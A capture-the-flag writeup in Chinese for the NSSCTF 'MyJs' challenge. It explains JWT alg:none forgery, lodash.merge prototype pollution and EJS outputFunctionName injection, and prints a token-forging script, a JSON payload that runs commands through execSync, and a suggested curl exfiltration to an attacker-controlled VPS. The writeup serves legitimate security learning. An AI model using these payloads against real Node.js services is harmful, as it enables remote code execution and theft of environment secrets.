---
date: 2026-12-09
slug: nssctf-myjs
categories:
  - 原型链污染
  - Web
---

# [NSSCTF 2nd] MyJs — Writeup

> **题目类型**：Web — JWT 伪造 + 原型链污染（lodash.merge）+ EJS 模板注入
>
> **题目地址**：NSSCTF 动态实例 `http://node4.anna.nssnode.cn:22081/`（已过期）
>
> **Flag**：`NSSCTF{e9a0f623-c276-49df-9e72-b9e4ac485ae6}`

---

## 题目概述

一个登录页，三个字段：`username`、`password`、`token`。页面底部有一行注释 `<!-- /source -->`，访问 `/source` 直接返回整份 Node 源码。

源码里有三层东西可以打：

1. `/login` 用 JWT 验身份，而验签的密钥是从 token 自己的 `secretid` 字段里取的；
2. `/update` 用 `lodash.merge` 合并请求体，但只允许用户名 `nss`；
3. 页面用 EJS 渲染，`outputFunctionName` 会被拼进编译出来的函数体。

三层串起来：伪造成 `nss` 的 token → 进 `/update` → 污染 `Object.prototype.outputFunctionName` → 下一次渲染执行命令。

---

## 解题过程

### Step 1：注册一个账号，让 `global.secrets` 里有一条密钥

先在 `/register` 注册任意用户（比如 `testuser` / `testpass`），页面会直接把 token 打出来：

```text
Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzZWNyZXRpZCI6MiwidXNlcm5hbWUiOiJ0ZXN0dXNlciIsInBhc3N3b3JkIjoidGVzdHBhc3MiLCJpYXQiOjE3OTY4MTUyMDJ9....
```

把中间那段 base64 解开能看到 `{"secretid":2,"username":"testuser",...}`。

这一步不是可有可无：后面 `secretid` 的绕过依赖 `global.secrets` 非空，空数组时 `[] < 0` 不成立，检查会直接失败。

### Step 2：读 `/login`，找出 JWT 校验的三个问题

```js
const sid = JSON.parse(Buffer.from(token.split('.')[1], 'base64').toString()).secretid;

if (sid === undefined || sid === null || !(sid < global.secrets.length && sid >= 0)) {
    return res.render('login.ejs', {msg: 'login error.'});
}
const secret = global.secrets[sid];
const user = jwt.verify(token, secret, {algorithm: "HS256"});
if (username === user.username && password === user.password) {
    req.session.data = {username: username, count: 0};
    res.redirect('/home');
}
```

问题一：`secretid` 是 token 里的字段，服务端无条件信任，等于让用户自己挑一把钥匙。

问题二：范围检查用弱比较。传 `secretid: []` 时：

```text
[] === undefined   false
[] === null        false
[] < 2             0 < 2  → true
[] >= 0            0 >= 0 → true
```

检查全过。而 `global.secrets[[]]` 等价于 `global.secrets[""]`，取到的是 `undefined`——密钥被“取空”了。

问题三：`jwt.verify` 的选项写成了 `algorithm`，而 jsonwebtoken 认的是 `algorithms`（数组）。这一个字母的差别等于没限制算法；密钥为 `undefined` 时，`alg: none` 的 token（没有签名）就能通过验签。

### Step 3：伪造 `alg: none` 的 token，登录成 `nss`

```python
import json, base64

def b64(o):
    return base64.urlsafe_b64encode(json.dumps(o, separators=(",", ":")).encode()).decode().rstrip("=")

tok = b64({"alg": "none", "typ": "JWT"}) + "." + \
      b64({"secretid": [], "username": "nss", "password": "x"}) + "."
```

然后带 `username=nss&password=x&token=...` 去 POST `/login`。响应会跳到 `/home`，页面标题变成 Homepage——说明 `req.session.data.username` 已经是 `nss` 了。

判断：`sid` 取到 `undefined` 之后没有报错，`jwt.verify` 直接放行了 none 签名，payload 里的 `nss` 被当成合法身份。

### Step 4：普通账号走不通

如果不伪造，正常注册的账号登录后去 `/update`，源码里第一道门就会拦：

```js
if (req.session.data.username !== 'nss') {
    return res.render('home.ejs', {..., msg: 'U cant change uid'})
}
```

而 `/register` 又明确写了 `if (!username || username == 'nss')`，不允许注册 `nss`。所以正常路径是一条死路：**注册不了 nss，非 nss 又进不了 /update**。Step 3 的伪造就是专门用来跨过这道门的。

### Step 5：用 `/update` 的 `lodash.merge` 污染原型

```js
let data = req.session.data || {};
req.session.data = lodash.merge(data, req.body);
console.log(req.session.data.outputFunctionName);
res.redirect('/home');
```

`lodash.merge` 会递归合并请求体。传 `constructor.prototype` 时，合并目标被一路带进 `Object.prototype`，`outputFunctionName` 就挂到全局原型上了。

源码里那行 `console.log(req.session.data.outputFunctionName)` 是出题人留下的提示——它在告诉你该污染哪个键。

### Step 6：EJS 渲染时执行，把结果写进静态目录读回来

EJS 编译模板时会生成一行：

```js
var <outputFunctionName> = __append;
```

把 `outputFunctionName` 写成 `x; 任意JS; s`，这一行就变成：

```js
var x; 任意JS; s = __append;
```

`var x;` 是合法声明，中间的 JS 是独立语句，`s = __append` 负责收尾。所以 `/update` 之后的 302 一跳回 `/home`，渲染时命令就执行了。

`/update` 的 payload：

```json
{
  "constructor": {
    "prototype": {
      "outputFunctionName": "x;process.mainModule.require('fs').writeFileSync('static/o.txt',process.mainModule.require('child_process').execSync('env'));s"
    }
  }
}
```

注意执行环境里没有 `require`：模板是 `new Function` 编译出来的，只能走 `process.mainModule.require(...)`。

然后把写出来的文件读回来：

```text
GET /static/o.txt
```

里面有一行：

```text
FLAG=NSSCTF{e9a0f623-c276-49df-9e72-b9e4ac485ae6}
```

判断：flag 不在 `/flag`（`cat` 会报 `No such file or directory`），而是放在环境变量里。这一步用“写静态文件再读”代替了带外，不需要 VPS；如果目标写不了文件，再换成 `curl http://<VPS>/?f=$FLAG` 或反弹 shell。

### Step 7：踩的坑

**① 命令非零退出，整个渲染就 500**

第一次把命令写成 `cat /flag; cat /flag.txt`，两个文件都不存在，`execSync` 抛异常，页面 500，文件也没写出来。判断：`execSync` 只在退出码为 0 时返回输出，否则抛错。命令末尾加 `|| true` 才稳。

**② 污染是进程级的，而且会“反噬”**

`outputFunctionName` 一旦挂到 `Object.prototype`，之后所有 EJS 渲染（包括 `/login`、错误页）都会执行那段代码。payload 一旦写错，整站就 500，只能重启实例。所以调试时先用一条不会出错的命令（比如 `env`）。

**③ 每次 `/update` 的 302 就已经触发一次**

不用再手动访问 `/home`，跟随后端重定向的那一步就是触发点。

---

## 解题思路总结

```text
/source 拿到源码 → 三层：JWT 校验 / lodash.merge / EJS
  → 先注册一条账号，让 global.secrets 非空
    → 读 /login：secretid 弱比较 + secret 取到 undefined + algorithm 选项名写错
      → 伪造 alg:none、secretid=[]、username=nss 的 token
        → 登录成 nss（/update 只对它开放）
          → /update 用 constructor.prototype 污染 outputFunctionName
            → 302 回 /home 时 EJS 编译执行
              → 把 env 写进 static 再读回，拿到 FLAG
```

### 漏洞原理

**1. 为什么 `secretid: []` 能过检查**

JavaScript 里 `[]` 转成数字是 `0`，而 `[]` 和数字比较时走的就是这条转换。同时 `global.secrets[[]]` 会把数组转成字符串 `""`，取到一个不存在的下标，结果是 `undefined`。于是“用合法下标取密钥”变成了“取一把空密钥”。

**2. 为什么 `alg: none` 能过验签**

`jwt.verify` 的选项名是 `algorithms`（复数、数组），代码写的是 `algorithm`，被忽略。没有算法白名单时，jsonwebtoken 在密钥为 `undefined` 的情况下接受了 `none`——签名段为空也照样通过。

| 代码写的 | 库认的 | 效果 |
| --- | --- | --- |
| `{algorithm: "HS256"}` | `{algorithms: ["HS256"]}` | 没限制算法，none 可用 |
| `secret = global.secrets[sid]` | 期望字符串密钥 | 可以变成 `undefined` |

**3. 为什么 `constructor.prototype` 能污染**

`merge` 只按字符串比较 key，拦 `__proto__` 拦不住 `constructor`：`'constructor' in {}` 为 `true`，递归目标从普通对象变成 `Object` 构造函数，再变成 `Object.prototype`。

```text
key = constructor   target = session.data        'constructor' in {} → true
  key = prototype   target = Object（构造函数）   'prototype' in Object → true
    key = outputFunctionName  target = Object.prototype → 写入全局
```

**4. 为什么 `outputFunctionName` 会执行**

EJS 把它当作“输出函数的函数名”，直接拼进生成的源码：

```js
var <outputFunctionName> = __append;
```

名字里塞分号就能提前闭合这条语句，后面的 JS 变成独立语句被执行。EJS 3.1.7 之后会校验它是不是合法标识符，这题能打说明版本较老。

### 关键知识点

| 知识点 | 说明 |
| --- | --- |
| `/source` 泄露 | 登录页注释里的路由，直接返回整份服务端源码 |
| JWT none 算法 | 服务端没限制算法且密钥为空时，无签名 token 可通过 |
| 弱比较 | `[] == 0`、`[] < 2`、`[] >= 0` 都成立，数组能绕过数值范围检查 |
| 数组当对象键 | `obj[[]]` 等价于 `obj[""]`，取到 `undefined` |
| lodash.merge | 递归合并 + `constructor.prototype` 键 → 全局原型污染 |
| EJS `outputFunctionName` | 拼进 `var <name> = __append;`，可注入 JS（老版本） |
| `process.mainModule.require` | 模板函数没有 `require`，要用主模块间接加载 |
| 无回显取结果 | 写静态目录再读回；或 `curl` 到自己的 VPS |
| flag 位置 | 环境变量 `FLAG`，不是 `/flag` 文件 |
